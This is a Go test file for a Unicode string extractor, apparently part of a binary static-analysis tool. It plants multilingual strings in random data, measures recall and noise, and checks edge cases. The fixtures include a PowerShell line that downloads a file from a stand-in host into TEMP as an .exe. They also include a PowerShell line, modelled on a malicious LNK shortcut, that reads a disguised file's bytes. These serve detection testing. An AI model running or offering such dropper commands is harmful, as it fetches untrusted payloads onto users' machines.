package strx

import (
	"bytes"
	"compress/zlib"
	"crypto/aes"
	"crypto/cipher"
	"encoding/binary"
	"slices"
	"testing"
	"unicode/utf16"
	"unicode/utf8"

	"staticbench/testdata/gen"
)

// recall is text in each script the Unicode pass must find, as UTF-16LE
// and as UTF-8, NUL-terminated the way binaries hold them.
var recall = map[string][]string{
	"latin": {
		"Données personnelles", "Configuración del sistema", "Größe der Datei", "Ação concluída",
		"Tiếng Việt có dấu", "Łódź i Kraków", "Paramètres réseau", "Überprüfung fehlgeschlagen",
	},
	"greek":    {"Καλημέρα κόσμε", "Αρχείο δεν βρέθηκε", "Ρυθμίσεις συστήματος", "Ελληνικά", "Κωδικός πρόσβασης"},
	"cyrillic": {"Файл не найден", "Привет, мир!", "Ошибка доступа", "Сохранить как", "Пароль неверный", "Документы", "Загрузка обновления", "Вверх"},
	"armenian": {"Բարեւ աշխարհ", "Ֆայլը չի գտնվել", "Հայերեն լեզու"},
	"hebrew":   {"שלום עולם", "הקובץ לא נמצא", "סיסמה שגויה", "הגדרות מערכת"},
	"arabic":   {"مرحبا بالعالم", "الملف غير موجود", "كلمة المرور خاطئة", "إعدادات النظام", "تحميل التحديث"},
	"chinese": {
		"文件不存在", "无法连接到服务器", "请输入密码", "正在下载更新", "用户名或密码错误",
		"檔案不存在", "無法連線到伺服器", "請輸入您的密碼", "系統設定已儲存",
	},
	"japanese": {"ファイルが見つかりません", "パスワードを入力してください", "設定を保存しました", "接続に失敗しました"},
	"korean":   {"파일을 찾을 수 없습니다", "비밀번호를 입력하세요", "서버에 연결할 수 없습니다", "시스템 설정"},
	"mixed": {
		`powershell -c "iwr http://x.invalid/a -o $env:TEMP\Документ.exe"`,
		`C:\用户\张伟\桌面\报告.docx`, "Copyright © 2024 Example Corp.", "Price: 10 € a month",
		`C:\Users\Иван\Desktop\отчёт.docx`,
	},
}

func utf16le(s string) []byte {
	var b []byte
	for _, u := range utf16.Encode([]rune(s)) {
		b = binary.LittleEndian.AppendUint16(b, u)
	}
	return b
}

// plant lays the recall strings out like a resource or .rdata section:
// each NUL-terminated, between stretches of random bytes.
func plant(t testing.TB, wide bool) (data []byte, at map[string]int) {
	t.Helper()
	at = map[string]int{}
	var b bytes.Buffer
	noise := gen.Random(1<<16, 11)
	k := 0
	for _, script := range slices.Sorted(func(yield func(string) bool) {
		for k := range recall {
			if !yield(k) {
				return
			}
		}
	}) {
		for _, v := range recall[script] {
			b.Write(noise[k : k+64])
			k += 64
			b.Write([]byte{0, 0})
			if b.Len()%2 == 1 {
				b.WriteByte(0)
			}
			at[v] = b.Len()
			if wide {
				b.Write(utf16le(v))
				b.Write([]byte{0, 0})
			} else {
				b.WriteString(v)
				b.WriteByte(0)
			}
		}
	}
	return b.Bytes(), at
}

func TestUnicodeRecall(t *testing.T) {
	for _, wide := range []bool{true, false} {
		kind := UTF8
		if wide {
			kind = Wide
		}
		data, at := plant(t, wide)
		got := map[int]string{}
		for _, s := range all(t, data, Options{Unicode: true}) {
			if s.Kind == kind {
				got[int(s.Offset)] = s.Value
			}
		}
		for _, script := range slices.Sorted(func(yield func(string) bool) {
			for k := range recall {
				if !yield(k) {
					return
				}
			}
		}) {
			found := 0
			for _, v := range recall[script] {
				if got[at[v]] == v {
					found++
				} else {
					t.Errorf("%s %s: %q not found (got %q)", kind, script, v, got[at[v]])
				}
			}
			t.Logf("recall %s %-8s %d/%d", kind, script, found, len(recall[script]))
		}
	}
}

// noiseInputs are high-entropy buffers: random bytes, a zlib stream and an
// AES-CTR "encrypted section", 4 MB each.
func noiseInputs(t testing.TB) map[string][]byte {
	t.Helper()
	const size = 4 << 20
	rnd := gen.Random(size, 3)
	var z bytes.Buffer
	w, _ := zlib.NewWriterLevel(&z, zlib.BestCompression)
	plain := gen.SizedPE(8<<20, 5)
	for z.Len() < size {
		_, _ = w.Write(plain)
		plain = gen.Random(1<<20, uint64(z.Len()))
		_, _ = w.Write(bytes.Repeat([]byte("the quick brown fox "), 1<<14))
	}
	_ = w.Close()
	blk, err := aes.NewCipher(gen.Random(16, 9))
	if err != nil {
		t.Fatal(err)
	}
	enc := make([]byte, size)
	cipher.NewCTR(blk, make([]byte, 16)).XORKeyStream(enc, gen.SizedPE(size, 2))
	return map[string][]byte{"random": rnd, "zlib": z.Bytes()[:size], "aes-ctr": enc}
}

// newKinds counts what Unicode adds: non-ASCII wide strings and UTF-8.
func newKinds(ss []String) (wide, u8, ascii int) {
	for _, s := range ss {
		switch {
		case s.Kind == UTF8:
			u8++
		case s.Kind == Wide && !isASCII(s.Value):
			wide++
		default:
			ascii++
		}
	}
	return
}

func isASCII(s string) bool { return utf8.RuneCountInString(s) == len(s) }

func TestUnicodeNoise(t *testing.T) {
	for name, data := range noiseInputs(t) {
		ss := all(t, data, Options{Unicode: true})
		wide, u8, ascii := newKinds(ss)
		mb := float64(len(data)) / (1 << 20)
		t.Logf("noise %-8s per MB: wide %.2f utf8 %.2f (ascii and ascii-wide %.0f)", name, float64(wide)/mb, float64(u8)/mb, float64(ascii)/mb)
		for _, s := range ss {
			if s.Kind == UTF8 || !isASCII(s.Value) {
				t.Logf("  %s %#x %q", s.Kind, s.Offset, s.Value)
			}
		}
		// Measured: 0 wide and 0.75-1 UTF-8 a MB, against about 4,850
		// ASCII and ASCII-wide junk strings a MB from the old passes.
		if float64(wide+u8)/mb > 2 {
			t.Errorf("%s: %d Unicode strings in %.0f MB of noise", name, wide+u8, mb)
		}
	}
}

// subsume is the plain strings old without those inside a Unicode
// string of uni of the same encoding (an ASCII piece in UTF-8 text, a
// wide ASCII piece in wide text at the same byte parity).
func subsume(old, uni []String) []String {
	var out []String
	for _, o := range old {
		in := false
		for _, u := range uni {
			sameLane := u.Kind == UTF8 || (o.Offset-u.Offset)%2 == 0 // a wide lane is one byte parity
			if (u.Kind == UTF8) == (o.Kind == ASCII) && sameLane && o.Offset >= u.Offset && o.End() <= u.End() {
				in = true
				break
			}
		}
		if !in {
			out = append(out, o)
		}
	}
	return out
}

// TestUnicodeAddsOnly checks Unicode changes the ASCII and printable-ASCII
// wide strings only by dropping the pieces of its own strings: every
// other existing string and key stays.
func TestUnicodeAddsOnly(t *testing.T) {
	inputs := noiseInputs(t)
	d, _ := plant(t, true)
	inputs["planted-wide"] = d
	d, _ = plant(t, false)
	inputs["planted-utf8"] = d
	inputs["pe"] = gen.SizedPE(1<<20, 1)
	for name, data := range inputs {
		var kept, uni []String
		for _, s := range all(t, data, Options{Unicode: true}) {
			if s.Kind != UTF8 && isASCII(s.Value) {
				kept = append(kept, s)
			} else {
				uni = append(uni, s)
			}
		}
		old := subsume(all(t, data, Options{}), uni)
		if !slices.Equal(old, kept) {
			t.Errorf("%s: Unicode changed the ASCII strings: %d before, %d after", name, len(old), len(kept))
		}
	}
}

func TestUnicodeRules(t *testing.T) {
	w := func(s string) []byte { return append(append([]byte{0, 0}, utf16le(s)...), 0, 0) }
	u := func(s string) []byte { return append(append([]byte{0}, s...), 0) }
	for _, tc := range []struct {
		name string
		data []byte
		want []string // the Unicode strings, in order
	}{
		{"wide cyrillic", w("Файл не найден"), []string{"Файл не найден"}},
		{"utf8 cyrillic", u("Файл не найден"), []string{"Файл не найден"}},
		{"ascii only", w("plain ascii"), nil},
		{"short", w("Файл"), nil},
		{"one cyrillic letter", w("HelloЖ"), nil},
		{"isolated accent", u("ab#é$cd"), nil},
		{"accent in a word", u("Données"), []string{"Données"}},
		{"neutral only", w("Copyright © 2024"), []string{"Copyright © 2024"}},
		{"neutral heavy", u("ab©©©©"), nil},
		{"climbing table", w("АБВГДЕЖЗ"), nil},
		{"repeated fill", w("ЖЖЖЖЖЖ"), nil},
		// Letters that only rise or only fall, with no
		// ASCII letter, are a sorted table at six (Armenian: five).
		{"sorted table", w("адзлпу"), nil},
		{"sorted table, falling", w("уплзда"), nil},
		{"sorted table, utf8", u("адзлпу"), nil},
		{"five rising letters", w("Вверх"), []string{"Вверх"}},
		{"five rising letters, lower", w("адзлп"), []string{"адзлп"}},
		{"rising beside ascii letters", w("адзлпу ok"), []string{"адзлпу ok"}},
		{"armenian sorted table", w("ԱԵԺԿՀ"), nil},
		{"armenian word of five", w("Բարեւ"), []string{"Բարեւ"}},
		{"cjk against noise", append(append([]byte{0x41, 0x41}, utf16le("文件不存在")...), 0x41, 0x41), nil},
		{"cjk boundaries", w("文件不存在"), []string{"文件不存在"}},
		{"rare cjk", w("丂丄丅丆丏"), nil},
		{"script change", w("Привет 世界你好吗"), []string{"Привет "}},
		{"utf8 overlong", u("ab\xe0\x81\x81cdef"), nil},
		{"utf8 surrogate", u("Файл\xed\xa0\x80ыыы"), nil},
		{"utf8 broken sequence", u("Фай\xd0л не"), nil},
		{"surrogate unit", append(append([]byte{0, 0}, utf16le("Файлы")...), 0x00, 0xd8, 0, 0), []string{"Файлы"}},
		{"private use", append(append([]byte{0, 0}, utf16le("Файл")...), 0x00, 0xe0, 0, 0), nil},
	} {
		t.Run(tc.name, func(t *testing.T) {
			var got []string
			for _, s := range all(t, tc.data, Options{Unicode: true, MinLen: 5}) {
				if s.Kind == UTF8 || !isASCII(s.Value) {
					got = append(got, s.Value)
				}
			}
			if !slices.Equal(got, tc.want) {
				t.Errorf("got %q, want %q", got, tc.want)
			}
		})
	}
}

// TestLatin1InASCIIText is the review's LNK case: a PowerShell command
// with a Russian file name read as Latin-1 ('§±§Ú§ã§î§Þ§à§®§£§¥', real
// UTF-16 in the file) comes out as one wide string, not two halves; and
// as UTF-8. Alone, without the ASCII words around it, the mojibake is
// still noise.
func TestLatin1InASCIIText(t *testing.T) {
	const cmd = "Set-Variable -Name path1 -Value '\u00a7\u00b1\u00a7\u00da\u00a7\u00e3\u00a7\u00ee\u00a7\u00de\u00a7\u00e0\u00a7\u00ae\u00a7\u00a3\u00a7\u00a5.pdf'; [System.IO.File]::ReadAllBytes($path1)"
	for _, wide := range []bool{true, false} {
		data := []byte{0, 0}
		if wide {
			data = append(append(data, utf16le(cmd)...), 0, 0)
		} else {
			data = append(append(data, cmd...), 0)
		}
		// One row: the ASCII pieces inside it are dropped (subsumed).
		var got []string
		for _, s := range all(t, data, Options{Unicode: true}) {
			got = append(got, s.Value)
		}
		if len(got) != 1 || got[0] != cmd {
			t.Errorf("wide %v: got %q", wide, got)
		}
	}
	// A piece that also stands alone elsewhere keeps that occurrence and
	// loses only the one inside the command.
	piece := "; [System.IO.File]::ReadAllBytes($path1)"
	data := append(append([]byte{0, 0}, utf16le(cmd)...), 0, 0, 0, 0)
	at := len(data)
	data = append(append(data, utf16le(piece)...), 0, 0)
	var pieces []int64
	n := 0
	for _, s := range all(t, data, Options{Unicode: true}) {
		n++
		if s.Value == piece {
			pieces = append(pieces, s.Offset)
		}
	}
	if n != 2 || len(pieces) != 1 || pieces[0] != int64(at) {
		t.Errorf("%d strings; the piece at %v, want only at %#x", n, pieces, at)
	}
	alone := append(append([]byte{0, 0}, utf16le("'\u00a7\u00b1\u00a7\u00da\u00a7\u00e3\u00a7\u00ee.pdf'")...), 0, 0)
	for _, s := range all(t, alone, Options{Unicode: true}) {
		if !isASCII(s.Value) {
			t.Errorf("the mojibake alone: %q", s.Value)
		}
	}
}
